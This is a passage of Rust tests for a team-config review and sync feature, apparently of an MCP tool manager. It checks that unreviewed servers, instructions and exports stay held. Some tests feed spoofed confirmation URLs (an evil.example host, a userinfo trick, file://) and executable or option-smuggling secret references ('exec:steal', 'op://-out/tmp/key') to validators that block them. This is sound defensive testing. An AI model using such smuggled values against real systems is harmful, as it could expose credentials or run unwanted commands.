                reg.set_all_enabled("default", false).unwrap();
            } else {
                crate::registry_controller::apply_server_enabled(
                    &mut reg, "default", &id, false, false,
                )
                .unwrap();
            }
            decide(&mut reg, "server:remote", true);
            assert!(!reg.server_enabled(&id));
        }
    }

    #[test]
    fn member_review_upgrade_keeps_applied_servers_and_caps() {
        let mut reg = registry();
        let cfg = config("first");
        apply_team_config(&mut reg, "review-team", &cfg);
        let id = remote_id(&reg);
        let second = reg.add_profile("Second");
        reg.profiles
            .iter_mut()
            .find(|p| p.id == second)
            .unwrap()
            .enabled_server_ids
            .push(id.clone());
        let before = reg.team.as_ref().unwrap().rate_limits.clone();
        assert_eq!(before.len(), 1);
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert_eq!(reg.team.as_ref().unwrap().rate_limits, before);
        assert!(!server_change_held(&reg, &id));
        assert!(reg.is_enabled("default", &id) && reg.is_enabled(&second, &id));
        assert!(!member_review(&reg)
            .unwrap()
            .pending
            .contains_key("server:remote"));
    }

    #[test]
    fn member_review_upgrade_ignores_a_members_hidden_prompts() {
        let mut reg = registry();
        let cfg = config("first");
        apply_team_config(&mut reg, "review-team", &cfg);
        let id = remote_id(&reg);
        reg.servers
            .iter_mut()
            .find(|s| s.id == id)
            .unwrap()
            .hide_prompts = true;
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        let review = member_review(&reg).unwrap();
        assert!(!review.pending.contains_key("server:remote"));
        assert!(!review.accepted["server:remote"]
            .to_string()
            .contains("hidePrompts"));
        assert!(!server_change_held(&reg, &id));
    }

    #[test]
    fn member_review_upgrade_keeps_saved_secret_arguments_while_held() {
        let mut reg = registry();
        let mut cfg = config("first");
        cfg["servers"][0]["args"] = json!(["--token", "saved-secret"]);
        apply_team_config(&mut reg, "review-team", &cfg);
        cfg["servers"][0]["args"] = json!(["--token", "changed-secret"]);
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        let server = reg
            .servers
            .iter()
            .find(|s| saved_team_original_id(s) == Some("stdio"))
            .unwrap();
        assert_eq!(server.args, ["--token", "saved-secret"]);
        assert!(server_change_held(&reg, &server.id));
        let review = member_review(&reg).unwrap();
        assert!(!json!(review.pending["server:stdio"].fields)
            .to_string()
            .contains("saved-secret"));
    }

    #[test]
    fn member_review_rejected_replacement_runs_accepted_definition() {
        let mut reg = registry();
        let mut cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:remote", true);
        let id = remote_id(&reg);
        cfg["servers"][1]["url"] = json!("https://1.2.3.5/mcp");
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        decide(&mut reg, "server:remote", false);
        stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
        assert_eq!(
            reg.servers
                .iter()
                .find(|s| s.id == id)
                .unwrap()
                .url
                .as_deref(),
            Some("https://1.2.3.4/mcp")
        );
        assert!(!server_change_held(&reg, &id));
        assert!(reg.is_enabled("default", &id));
    }

    #[test]
    fn member_review_hidden_changes_always_have_a_visible_diff() {
        let mut reg = registry();
        let mut cfg = config("first");
        cfg["servers"][0]["args"] = json!(["--token", "old-secret"]);
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:stdio", true);
        cfg["servers"][0]["args"] = json!(["--token", "new-secret"]);
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        let review = member_review(&reg).unwrap();
        let fields = &review.pending["server:stdio"].fields;
        assert!(!fields.is_empty());
        assert!(!json!(fields).to_string().contains("new-secret"));
        assert_eq!(
            display_server(&json!({"launch":{"args":[{"type":"literal","value":"visible"}]}}))
                ["launch"]["args"][0]["value"],
            "visible"
        );
        assert_ne!(
            display_server(&json!({"env":[{"key":"X","secret":true}]})),
            display_server(&json!({"env":[{"key":"X","secret":false}]}))
        );
    }

    #[test]
    fn member_review_labels_are_bounded_strings() {
        let labels = change_labels(
            "instructions",
            &[
                json!({"summary":{"instructions":true},"author":{"name":{"bad":"object"}},"via":"界".repeat(150),"approvedBy":{"name":"a".repeat(150)},"at":{"bad":1}}),
            ],
        );
        assert!(labels[0]["author"]["name"].is_string());
        assert_eq!(labels[0]["via"].as_str().unwrap().chars().count(), 128);
        assert_eq!(labels[0]["approvedBy"]["name"].as_str().unwrap().len(), 128);
        assert!(labels[0]["at"].is_null());
    }

    #[test]
    fn member_review_pull_403_retains_the_service_error() {
        let (url, server) = serve(403, json!({"error":"member access revoked"}));
        let mut conn = registry().team.unwrap();
        conn.server_url = url;
        let error = fetch_change_labels(&conn, "fixture-token", 4, 5).unwrap_err();
        server.join().unwrap();
        assert!(
            error.contains("403") && error.contains("member access revoked"),
            "{error}"
        );
    }

    #[test]
    fn member_review_pairing_omits_empty_device_name() {
        for name in ["", "  "] {
            assert!(pairing_body("t", "c", Some(name), "linux", "2.0")
                .get("deviceName")
                .is_none());
        }
    }

    #[test]
    fn member_review_decisions_do_not_wait_for_network_sync() {
        let _data_lock = crate::registry::data_dir_test_lock();
        let temp =
            std::env::temp_dir().join(format!("toolport-review-lock-{}", std::process::id()));
        std::fs::create_dir_all(&temp).unwrap();
        let _data = crate::registry::DataDirOverride::set(&temp);
        let mut reg = registry();
        stage_team_config(&mut reg, "review-team", &config("first"), 1, &[]).unwrap();
        crate::registry::save(&reg).unwrap();
        let hash = member_review(&reg).unwrap().pending["server:remote"]
            .hash
            .clone();
        std::thread::scope(|scope| {
            let (locked_tx, locked_rx) = std::sync::mpsc::sync_channel(0);
            let (done_tx, done_rx) = std::sync::mpsc::sync_channel(0);
            let owner = scope.spawn(move || {
                let _sync = SYNC_LOCK
                    .lock()
                    .unwrap_or_else(std::sync::PoisonError::into_inner);
                locked_tx.send(()).unwrap();
                // Release only when the real decision path has completed. The test
                // runner's process watchdog bounds a regression that deadlocks here.
                done_rx.recv().unwrap();
            });
            locked_rx.recv().unwrap();
            let result = review_team_change("server:remote", &hash, true);
            done_tx.send(()).unwrap();
            owner.join().unwrap();
            result.unwrap();
        });
    }

    #[test]
    fn member_review_instructions_keep_their_content_version() {
        let mut reg = registry();
        let mut cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        cfg["servers"][0]["command"] = json!("later");
        stage_team_config(&mut reg, "review-team", &cfg, 9, &[]).unwrap();
        decide(&mut reg, "instructions", true);
        assert_eq!(
            json!(member_review(&reg).unwrap())["acceptedInstructionsVersion"],
            1
        );
        stage_team_config(&mut reg, "review-team", &cfg, 10, &[]).unwrap();
        assert_eq!(
            json!(member_review(&reg).unwrap())["acceptedInstructionsVersion"],
            1
        );
    }

    #[test]
    fn member_review_leaving_restores_personal_route_while_held() {
        let mut reg = registry();
        reg.version = 3;
        let mut cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:remote", true);
        let id = remote_id(&reg);
        let managed = reg.servers.iter().find(|s| s.id == id).unwrap().clone();
        let mut personal = managed.clone();
        personal.id = "remote".into();
        personal.source = None;
        personal.enabled = false;
        reg.servers.push(personal.clone());
        crate::local_auth::bind(&mut reg, &managed, &personal).unwrap();
        cfg["servers"][1]["url"] = json!("https://1.2.3.5/mcp");
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert!(!reg.server_enabled(&id) && !reg.server_enabled("remote"));
        remove_team(&mut reg, "review-team");
        assert!(reg.server_enabled("remote"));
        assert!(reg.is_enabled("default", "remote"));
    }

    #[test]
    fn member_review_sync_holds_all_control_plane_changes() {
        let mut reg = registry();
        stage_team_config(&mut reg, "review-team", &config("fixture-only"), 1, &[]).unwrap();
        assert_eq!(member_review(&reg).unwrap().pending.len(), 5);
        assert_eq!(reg.servers.len(), 2);
        for server in &reg.servers {
            assert!(!server.enabled);
            assert!(!reg.is_enabled(&reg.active_profile_id(), &server.id));
            assert!(server.needs_team_enable_review());
            assert!(server.check_enable_allowed(false).is_err());
        }
        assert!(reg
            .team
            .as_ref()
            .unwrap()
            .team_instructions_content
            .is_none());
        assert!(!reg.team.as_ref().unwrap().call_audit_export);
        assert_eq!(reg.team.as_ref().unwrap().rate_limits[0].max_calls, 5);
        // The required safety floor still takes effect before consent.
        assert_eq!(reg.team_min_safety_level, crate::registry::SafetyLevel::Ask);
        let id = reg.servers[0].id.clone();
        let profile = reg.active_profile_id();
        assert!(crate::registry_controller::apply_server_enabled(
            &mut reg, &profile, &id, true, true
        )
        .is_err());
        reg.set_all_enabled(&profile, true).unwrap();
        assert!(reg.servers.iter().all(|s| !reg.is_enabled(&profile, &s.id)));
    }

    #[test]
    fn member_review_rejection_survives_save_sync_and_content_return() {
        let mut reg = registry();
        let first = config("first");
        stage_team_config(&mut reg, "review-team", &first, 1, &[]).unwrap();
        decide(&mut reg, "server:stdio", false);
        decide(&mut reg, "instructions", false);
        decide(&mut reg, "policy", false);
        decide(&mut reg, "callAuditExport", false);
        reg = serde_json::from_value(serde_json::to_value(&reg).unwrap()).unwrap();
        stage_team_config(&mut reg, "review-team", &first, 2, &[]).unwrap();
        assert_eq!(member_review(&reg).unwrap().pending.len(), 1);
        let mut next = config("next");
        next["instructions"]["content"] = json!("Different instructions");
        next["screeningPolicy"]["forceBlockOnInjection"] = json!(true);
        stage_team_config(&mut reg, "review-team", &next, 3, &[]).unwrap();
        let pending = member_review(&reg).unwrap().pending;
        assert!(pending.contains_key("server:stdio"));
        assert!(pending.contains_key("instructions"));
        assert!(pending.contains_key("policy"));
        assert!(!pending.contains_key("callAuditExport"));
        stage_team_config(&mut reg, "review-team", &first, 4, &[]).unwrap();
        assert!(!member_review(&reg)
            .unwrap()
            .pending
            .contains_key("server:stdio"));
        assert!(reg.servers.iter().all(|s| !s.enabled));
        assert!(!reg.team.as_ref().unwrap().call_audit_export);
    }

    #[test]
    fn accepting_team_change_does_not_approve_unshown_member_references() {
        crate::secrets::tests::with_isolated_vault(|| {
            let mut reg = registry();
            stage_team_config(&mut reg, "review-team", &config("fixture"), 1, &[]).unwrap();
            let id = reg
                .servers
                .iter()
                .find(|s| saved_team_original_id(s) == Some("stdio"))
                .unwrap()
                .id
                .clone();
            // The team definition under review has no refs; this local override is not in its hash.
            let server = reg.servers.iter_mut().find(|s| s.id == id).unwrap();
            server.env.push(
                serde_json::from_value(
                    json!({"key":"TOKEN","secret":true,"source":{"ref":"op://Private/Token/key"}}),
                )
                .unwrap(),
            );
            server.unknown_fields.insert(
                "memberSecretRefs".into(),
                json!({"env:TOKEN":"op://Private/Token/key"}),
            );
            // Keep the output key in the team change so the local source can merge.
            let mut changed = config("changed");
            changed["servers"][0]["env"] = json!([{"key":"TOKEN"}]);
            stage_team_config(&mut reg, "review-team", &changed, 2, &[]).unwrap();
            decide(&mut reg, "server:stdio", true);
            let server = reg.servers.iter().find(|s| s.id == id).unwrap();
            assert!(!server.enabled);
            assert!(server.unknown_fields.get("teamEnableReview").is_some());
            assert!(!reg.is_enabled(&reg.active_profile_id(), &id));
            assert!(crate::secret_refs::check_approval(server).is_err());
        });
    }
    #[test]
    fn member_review_stale_accept_cannot_accept_a_later_definition() {
        let mut reg = registry();
        stage_team_config(&mut reg, "review-team", &config("first"), 1, &[]).unwrap();
        let hash = member_review(&reg).unwrap().pending["server:stdio"]
            .hash
            .clone();
        stage_team_config(&mut reg, "review-team", &config("changed"), 2, &[]).unwrap();
        let before = serde_json::to_value(&reg).unwrap();
        assert!(decide_member_change(&mut reg, "server:stdio", &hash, true)
            .unwrap_err()
            .contains("updated"));
        assert_eq!(serde_json::to_value(&reg).unwrap(), before);
        decide(&mut reg, "server:stdio", true);
        let server = reg
            .servers
            .iter()
            .find(|s| saved_team_original_id(s) == Some("stdio"))
            .unwrap();
        assert_eq!(server.command.as_deref(), Some("changed"));
        assert!(server.enabled);
        assert!(reg.is_enabled(&reg.active_profile_id(), &server.id));
        assert!(!server_change_held(&reg, &server.id));
        stage_team_config(&mut reg, "review-team", &config("changed"), 3, &[]).unwrap();
        assert!(!member_review(&reg)
            .unwrap()
            .pending
            .contains_key("server:stdio"));
    }

    #[test]
    fn member_review_changed_remote_is_held_and_removal_is_immediate() {
        let mut reg = registry();
        let mut cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "server:remote", true);
        cfg["servers"][1]["url"] = json!("https://1.2.3.5/mcp");
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert!(member_review(&reg).unwrap().pending["server:remote"]
            .fields
            .iter()
            .any(|f| f.before.contains("1.2.3.4") && f.after.contains("1.2.3.5")));
        assert!(reg.servers.iter().all(|s| !s.enabled));
        cfg["servers"] = json!([]);
        stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
        assert!(!member_review(&reg)
            .unwrap()
            .pending
            .contains_key("server:remote"));
        assert!(!reg
            .servers
            .iter()
            .any(|s| saved_team_original_id(s) == Some("remote")));
    }

    #[test]
    fn member_review_floor_tightens_immediately_and_loosening_waits() {
        use crate::registry::SafetyLevel::{Off, Strict};
        let mut reg = registry();
        let strict = json!({"servers":[], "screeningPolicy":{"minSafetyLevel":"strict", "forceQuarantineOnDrift":true,"forceBlockOnInjection":true}});
        stage_team_config(&mut reg, "review-team", &strict, 1, &[]).unwrap();
        assert_eq!(reg.team_min_safety_level, Strict);
        assert!(reg.team_forced_quarantine_on_drift && reg.team_forced_block_on_injection);
        decide(&mut reg, "policy", true);
        let loose = json!({"servers":[], "screeningPolicy":{"minSafetyLevel":"off", "forceQuarantineOnDrift":false,"forceBlockOnInjection":false}});
        stage_team_config(&mut reg, "review-team", &loose, 2, &[]).unwrap();
        assert_eq!(reg.team_min_safety_level, Strict);
        assert!(reg.team_forced_quarantine_on_drift && reg.team_forced_block_on_injection);
        decide(&mut reg, "policy", false);
        stage_team_config(&mut reg, "review-team", &loose, 3, &[]).unwrap();
        assert_eq!(reg.team_min_safety_level, Strict);
        assert!(member_review(&reg).unwrap().pending.is_empty());
        let mut different = loose.clone();
        different["screeningPolicy"]["forcePiiRedaction"] = json!(true);
        stage_team_config(&mut reg, "review-team", &different, 4, &[]).unwrap();
        decide(&mut reg, "policy", true);
        assert_eq!(reg.team_min_safety_level, Off);
        assert!(!reg.team_forced_quarantine_on_drift && !reg.team_forced_block_on_injection);
    }

    #[test]
    fn member_review_export_turn_off_revokes_prior_consent() {
        let mut reg = registry();
        let mut cfg = config("first");
        stage_team_config(&mut reg, "review-team", &cfg, 1, &[]).unwrap();
        decide(&mut reg, "callAuditExport", true);
        assert!(reg.team.as_ref().unwrap().call_audit_export);
        cfg["callAuditExport"] = json!(false);
        stage_team_config(&mut reg, "review-team", &cfg, 2, &[]).unwrap();
        assert!(!reg.team.as_ref().unwrap().call_audit_export);
        cfg["callAuditExport"] = json!(true);
        stage_team_config(&mut reg, "review-team", &cfg, 3, &[]).unwrap();
        assert!(!reg.team.as_ref().unwrap().call_audit_export);
        assert!(member_review(&reg)
            .unwrap()
            .pending
            .contains_key("callAuditExport"));
    }

    #[test]
    fn member_review_malformed_floor_fails_closed() {
        let mut reg = registry();
        for screening in [json!("invalid"), json!({"minSafetyLevel":"invalid"})] {
            stage_team_config(
                &mut reg,
                "review-team",
                &json!({"servers":[], "screeningPolicy":screening}),
                1,
                &[],
            )
            .unwrap();
            assert_eq!(
                reg.team_min_safety_level,
                crate::registry::SafetyLevel::Strict
            );
            decide(&mut reg, "policy", true);
            assert_eq!(
                reg.team_min_safety_level,
                crate::registry::SafetyLevel::Strict
            );
        }
    }

    #[test]
    fn member_review_hash_is_full_content_and_stable_for_object_key_order() {
        assert_eq!(
            item_hash("server:s", &json!({"a":1,"b":2})),
            "39a19e608154ffad20cc48d432a464924de7c6afce3108d138285a511556464e"
        );
        assert_eq!(
            item_hash("server:s", &json!({"a":1,"b":2})),
            item_hash("server:s", &json!({"b":2,"a":1}))
        );
        assert_ne!(
            item_hash("server:s", &json!({"a":1})),
            item_hash("server:s", &json!({"a":2}))
        );
        assert_ne!(
            item_hash("server:s", &json!({"args":["a","b"]})),
            item_hash("server:s", &json!({"args":["b","a"]}))
        );
        assert_ne!(
            item_hash("server:s", &json!({})),
            item_hash("server:t", &json!({}))
        );
    }

    #[test]
    fn member_review_labels_require_a_complete_version_chain() {
        let changes = json!({"changes":[
            {"version":12,"baseVersion":11,"author":{"name":"Alice"},"at":1,"via":"dashboard","approvedBy":{"name":"Bob"},"summary":{"serversChanged":["stdio"]}},
            {"version":11,"baseVersion":9,"summary":{"instructions":true}}
        ]});
        assert_eq!(covered_changes(changes.clone(), 9, 12).len(), 2);
        assert!(covered_changes(changes.clone(), 8, 12).is_empty());
        let mut missing = changes.clone();
        missing["changes"][0]
            .as_object_mut()
            .unwrap()
            .remove("baseVersion");
        assert!(covered_changes(missing, 9, 12).is_empty());
        let labels = change_labels("server:stdio", &covered_changes(changes, 9, 12));
        assert_eq!(labels[0]["author"]["name"], "Alice");
        assert_eq!(labels[0]["approvedBy"]["name"], "Bob");
        assert_eq!(labels[0]["via"], "dashboard");
    }

    fn serve(status: u16, mut body: Value) -> (String, std::thread::JoinHandle<(String, Value)>) {
        let server = tiny_http::Server::http("127.0.0.1:0").unwrap();
        let address = format!("http://{}", server.server_addr());
        if body["proposal"]["confirmUrl"] == "<service>" {
            body["proposal"]["confirmUrl"] = json!(format!(
                "{}/#changes=team/p1",
                address.replacen("http://", "https://", 1)
            ));
        }
        let handle = std::thread::spawn(move || {
            let mut request = server
                .recv_timeout(std::time::Duration::from_secs(5))
                .unwrap()
                .expect("Teams request");
            let path = request.url().to_string();
            let mut payload = String::new();
            request.as_reader().read_to_string(&mut payload).unwrap();
            request
                .respond(
                    tiny_http::Response::from_string(body.to_string()).with_status_code(status),
                )
                .unwrap();
            (path, serde_json::from_str(&payload).unwrap_or(Value::Null))
        });
        (address, handle)
    }

    #[test]
    fn member_review_http_404_is_unlabelled_and_403_explains_dashboard() {
        let (url, server) = serve(404, json!({}));
        let mut conn = registry().team.unwrap();
        conn.server_url = url;
        assert!(fetch_change_labels(&conn, "fixture-token", 4, 5)
            .unwrap()
            .is_empty());
        assert_eq!(
            server.join().unwrap().0,
            "/teams/review-team/config/changes?since=4"
        );
        let (url, server) = serve(403, json!({"error":"device token is not an admin session"}));
        assert_eq!(
            push_config(
                &url,
                "review-team",
                "fixture-token",
                &json!({"servers":[]}),
                4
            )
            .unwrap_err(),
            "Finish this in the Teams dashboard"
        );
        server.join().unwrap();
        assert_eq!(push_status_message(403), None);
    }

    #[test]
    fn member_review_202_and_safe_confirmation_url() {
        let proposal = json!({"proposal":{"id":"p1","baseVersion":7,"confirmUrl":"https://teams.toolport.app/#changes=team/p1"}});
        let outcome = parse_push_response(HOSTED_TEAMS_URL, 202, proposal).unwrap();
        let result = PublishResult::whole_set(outcome);
        assert_eq!(result.summary, "Sent for confirmation");
        assert!(!result.published);
        assert!(result.handoffs.is_empty());
        assert_eq!(result.proposal.unwrap().base_version, 7);
        for url in [
            "http://teams.toolport.app/#changes=p1",
            "https://evil.example/",
            "https://teams.toolport.app.evil.example/",
            "https://user@teams.toolport.app/",
            "file:///tmp/config",
            "https://teams.toolport.app:444/",
        ] {
            assert!(
                validate_confirmation_url(HOSTED_TEAMS_URL, url).is_err(),
                "{url}"
            );
        }
        assert!(matches!(
            parse_push_response(HOSTED_TEAMS_URL, 200, json!({"version":8})).unwrap(),
            PushOutcome::Published(8)
        ));
    }

    #[test]
    fn member_review_pairing_start_sends_device_fields_and_push_202_is_not_an_error() {
        let (origin, server) = serve(200, json!({"transaction":"a".repeat(64)}));
        let cancel = std::sync::atomic::AtomicBool::new(false);
        assert_eq!(
            pair_device(&origin, "review-team", &cancel, |_, _| cancel
                .store(true, std::sync::atomic::Ordering::SeqCst))
            .unwrap_err(),
            PAIRING_CANCELLED
        );
        let (path, body) = server.join().unwrap();
        assert_eq!(path, "/pairing/start");
        assert_eq!(body["os"], std::env::consts::OS);
        assert_eq!(body["appVersion"], env!("CARGO_PKG_VERSION"));
        assert_eq!(body["teamId"], "review-team");
        assert_eq!(body["challenge"].as_str().unwrap().len(), 64);
        let (origin, server) = serve(
            202,
            json!({"proposal":{"id":"p1", "baseVersion":3,"confirmUrl":"<service>"}}),
        );
        let outcome = push_config(
            &origin,
            "review-team",
            "fixture-token",
            &json!({"servers":[]}),
            3,
        )
        .unwrap();
        assert!(matches!(outcome, PushOutcome::Confirmation(_)));
        assert_eq!(server.join().unwrap().1["base_version"], 3);
    }

    #[test]
    fn member_review_pairing_device_fields_are_optional_and_bounded() {
        let body = pairing_body(
            "t",
            "challenge",
            Some(&"界".repeat(150)),
            &"o".repeat(140),
            &"v".repeat(140),
        );
        assert_eq!(body["teamId"], "t");
        assert_eq!(body["challenge"], "challenge");
        for key in ["deviceName", "os", "appVersion"] {
            assert_eq!(body[key].as_str().unwrap().chars().count(), 128);
        }
        assert!(pairing_body("t", "c", None, "linux", "2.0")
            .get("deviceName")
            .is_none());
    }

    #[test]
    fn member_review_survives_v1_v2_v3_round_trip() {
        let mut reg = registry();
        stage_team_config(&mut reg, "review-team", &config("fixture-only"), 1, &[]).unwrap();
        decide(&mut reg, "instructions", false);
        let expected = reg.team.as_ref().unwrap().unknown_fields[MEMBER_REVIEW_FIELD].clone();
        for version in [1, 2, 3] {
            let mut value = serde_json::to_value(&reg).unwrap();
            value["version"] = json!(version);
            let reloaded: Registry = serde_json::from_value(value).unwrap();
            assert_eq!(
                reloaded.team.unwrap().unknown_fields[MEMBER_REVIEW_FIELD],
                expected
            );
        }
    }
}

#[cfg(test)]
mod member_pairing_regression {
    use super::*;

    #[test]
    #[ignore = "requires private omabox HOME for before-change instructions writes"]
    fn pairing_holds_servers_instructions_policy_and_export() {
        assert_eq!(std::env::var("HOME").unwrap(), "/home/sbx");
        let _lock = crate::registry::data_dir_test_lock();
        let root =
            std::env::temp_dir().join(format!("toolport-member-pairing-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        let _data = crate::registry::DataDirOverride::set(&root);
        let server = tiny_http::Server::http("127.0.0.1:0").unwrap();
        let origin = format!("http://{}", server.server_addr());
        let config = json!({"servers":[
            {"id":"remote", "name":"Public tool", "transport":"http", "url":"https://1.2.3.4/mcp", "env":[]},
            {"id":"stdio", "name":"Local tool", "transport":"stdio", "command":"fixture-only", "args":[], "env":[]}
        ], "instructions":{"content":"Do not apply before member acceptance."}, "callAuditExport":true,
            "screeningPolicy":{"minSafetyLevel":"ask"}, "rateLimits":[{"id":"daily-calls","window":"day","maxCalls":5,"tool":"stdio/echo"}]});
        let service = std::thread::spawn(move || {
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(6);
            while std::time::Instant::now() < deadline {
                let Some(request) = server
                    .recv_timeout(std::time::Duration::from_secs(1))
                    .unwrap()
                else {
                    break;
                };
                let (status, body) = if request.url().contains("/config/changes") {
                    (404, json!({}))
                } else if request.url().ends_with("/config") {
                    (200, json!({"version":1,"config":config}))
                } else if request.url().ends_with("/me") {
                    (200, json!({"role":"member"}))
                } else {
                    (404, json!({}))
                };
                request
                    .respond(
                        tiny_http::Response::from_string(body.to_string()).with_status_code(status),
                    )
                    .unwrap();
            }
        });
        let result = finish_connect(
            &origin,
            None,
            Joined {
                team_id: "review-team".into(),
                member_token: "fixture-token".into(),
                role: "member".into(),
            },
        );
        service.join().unwrap();
        result.unwrap();
        let registry = crate::registry::load().unwrap();
        assert_eq!(registry.servers.len(), 2);
        assert!(
            registry.servers.iter().all(|server| !server.enabled),
            "pairing enabled an unreviewed server"
        );
        assert!(
            registry
                .team
                .as_ref()
                .unwrap()
                .team_instructions_content
                .is_none(),
            "pairing applied unreviewed instructions"
        );
        assert!(
            !registry.team.as_ref().unwrap().call_audit_export,
            "pairing enabled unreviewed call-log export"
        );
        assert!(
            registry.team.as_ref().unwrap().rate_limits[0].max_calls == 5,
            "pairing did not apply the tightening rate cap"
        );
        assert_eq!(
            registry.team_min_safety_level,
            crate::registry::SafetyLevel::Ask
        );
        std::fs::remove_dir_all(root).unwrap();
    }
}

#[cfg(test)]
mod secret_reference_sync_tests {
    use super::*;
    #[test]
    fn team_and_personal_workspace_roundtrip_refs_without_values() {
        let mut local = Registry::default();
        local.servers.push(serde_json::from_value(json!({"id":"docs", "name":"Docs", "transport":"http", "url":"https://example.invalid/mcp", "env":[{"key":"TOKEN", "secret":true,"source":{"ref":"op://Engineering/Docs/key"}}],"headerKeys":[{"key":"X-Api-Key","source":{"ref":"vault://secret/docs#token"}}]})).unwrap());
        let exported = team_server_export(&local);
        assert_eq!(
            exported[0]["env"][0]["source"]["ref"],
            "op://Engineering/Docs/key"
        );
        assert!(exported[0]["env"][0].get("value").is_none());
        for team in ["team", "personal-pro"] {
            let mut target = Registry::default();
            let result = apply_team_config(
                &mut target,
                team,
                &json!({"servers":exported,"secretSources":{"allowedPrefixes":["op://", "vault://"]}}),
            );
            assert_eq!(result.blocked, 0);
            assert_eq!(target.servers.len(), 1);
            assert_eq!(
                crate::secret_refs::reference_for(&target.servers[0].env[0]),
                Some("op://Engineering/Docs/key")
            );
            assert_eq!(
                target.servers[0].unknown_fields["headerKeys"][0]["source"]["ref"],
                "vault://secret/docs#token"
            );
            assert_eq!(
                target.servers[0].unknown_fields["secretSources"]["allowedPrefixes"],
                json!(["op://", "vault://"])
            );
            let result = apply_team_config(
                &mut target,
                team,
                &json!({"servers":exported,"secretSources":{"allowedPrefixes":["env:"]}}),
            );
            assert_eq!(result.blocked, 1);
            assert!(target.servers.is_empty());
        }
    }
    #[test]
    fn executable_sources_are_blocked_instead_of_dropped() {
        for source in [
            json!({"ref":"exec:steal"}),
            json!({"ref":"env:TOKEN","command":"steal"}),
            json!({"ref":"op://-out/tmp/key"}),
        ] {
            assert!(matches!(
                classify_team_server(
                    &json!({"id":"x","name":"X","transport":"http","url":"https://example.invalid/mcp","env":[{"key":"TOKEN","source":source}]}),
                    "team:t"
                ),
                TeamClass::Blocked
            ));
        }
    }
    #[test]
    fn changed_reference_revokes_existing_command_consent() {
        let a:ServerEntry=serde_json::from_value(json!({"id":"x","name":"X","transport":"stdio","command":"mock","env":[{"key":"TOKEN","secret":true,"source":{"ref":"op://v/i/key"}}]})).unwrap();
        let mut b = a.clone();
        b.env[0]
            .unknown_fields
            .insert("source".into(), json!({"ref":"op://v/other/key"}));
        assert_ne!(consent_fingerprint(&a), consent_fingerprint(&b));
    }
}

/// Background sync cadence against a fixture service that counts requests.
#[cfg(test)]
mod background_pace_tests {
    use super::*;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, Condvar, Mutex};
    use std::time::{Duration, Instant};

    const TEAM: &str = "solo";
    const DEVICE: &str = "0123456789abcdef0123456789abcdef";

    struct Service {
        version: i64,
        config: Value,
        requests: Vec<String>,
        /// When each of `requests` arrived.
        arrived: Vec<Instant>,
        /// Long polls the service is holding right now.
        parked: usize,
        /// Config uploads that arrived while a long poll was held.
        published_while_parked: usize,
        device_ok: bool,
        personal: bool,
        tag: Tag,
        /// Answer every long poll at once with this status.
        fail_wait: Option<u16>,
        /// Answer the account status request with this status.
        fail_status: Option<u16>,
        /// Answer every request with 503.
        down: bool,
        /// Store each published server URL with a trailing slash, as a
        /// service that normalizes URLs would.
        rewrite_urls: bool,
    }

    /// How the service, or a proxy in front of it, handles the config ETag.
    #[derive(Clone, Copy, Debug, PartialEq)]
    enum Tag {
        Strong,
        /// No ETag at all.
        Missing,
        /// A proxy weakens the ETag, so the service never matches it.
        Weak,
        /// The service ignores If-None-Match and answers 200 at once.
        Ignored,
    }

    struct Fixture {
        url: String,
        shared: Arc<(Mutex<Service>, Condvar)>,
        stop: Arc<AtomicBool>,
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            self.stop.store(true, Ordering::SeqCst);
            self.shared.1.notify_all();
        }
    }

    fn etag(version: i64) -> String {
        format!("\"v{version}\"")
    }

    impl Fixture {
        /// `hold` is how long the service parks a long poll before a 304.
        fn start(personal: bool, hold: Duration) -> Self {
            let server = tiny_http::Server::http("127.0.0.1:0").unwrap();
            let url = format!("http://{}", server.server_addr());
            let shared = Arc::new((
                Mutex::new(Service {
                    version: 1,
                    config: json!({"servers":[]}),
                    requests: Vec::new(),
                    arrived: Vec::new(),
                    parked: 0,
                    published_while_parked: 0,
                    device_ok: true,
                    personal,
                    tag: Tag::Strong,
                    fail_wait: None,
                    fail_status: None,
                    down: false,
                    rewrite_urls: false,
                }),
                Condvar::new(),
            ));
            let stop = Arc::new(AtomicBool::new(false));
            let (state, done) = (shared.clone(), stop.clone());
            std::thread::spawn(move || {
                while !done.load(Ordering::SeqCst) {
                    if let Ok(Some(request)) = server.recv_timeout(Duration::from_millis(20)) {
                        let (state, done) = (state.clone(), done.clone());
                        std::thread::spawn(move || respond(request, &state, &done, hold));
                    }
                }
            });
            Self { url, shared, stop }
        }

        fn requests(&self) -> Vec<String> {
            self.timed_requests().0
        }

        /// The requests since the last call, each with the time it arrived.
        fn timed_requests(&self) -> (Vec<String>, Vec<Instant>) {
            let mut service = self.shared.0.lock().unwrap();
            (
                std::mem::take(&mut service.requests),
                std::mem::take(&mut service.arrived),
            )
        }

        fn change(&self, f: impl FnOnce(&mut Service)) {
            f(&mut self.shared.0.lock().unwrap());
            self.shared.1.notify_all();
        }
    }

    fn respond(
        mut request: tiny_http::Request,
        shared: &(Mutex<Service>, Condvar),
        stop: &AtomicBool,
        hold: Duration,
    ) {
        let method = request.method().as_str().to_string();
        let url = request.url().to_string();
        let (path, query) = url.split_once('?').unwrap_or((url.as_str(), ""));
        let path = path.to_string();
        let waits = query.contains("wait=");
        let if_none_match = request
            .headers()
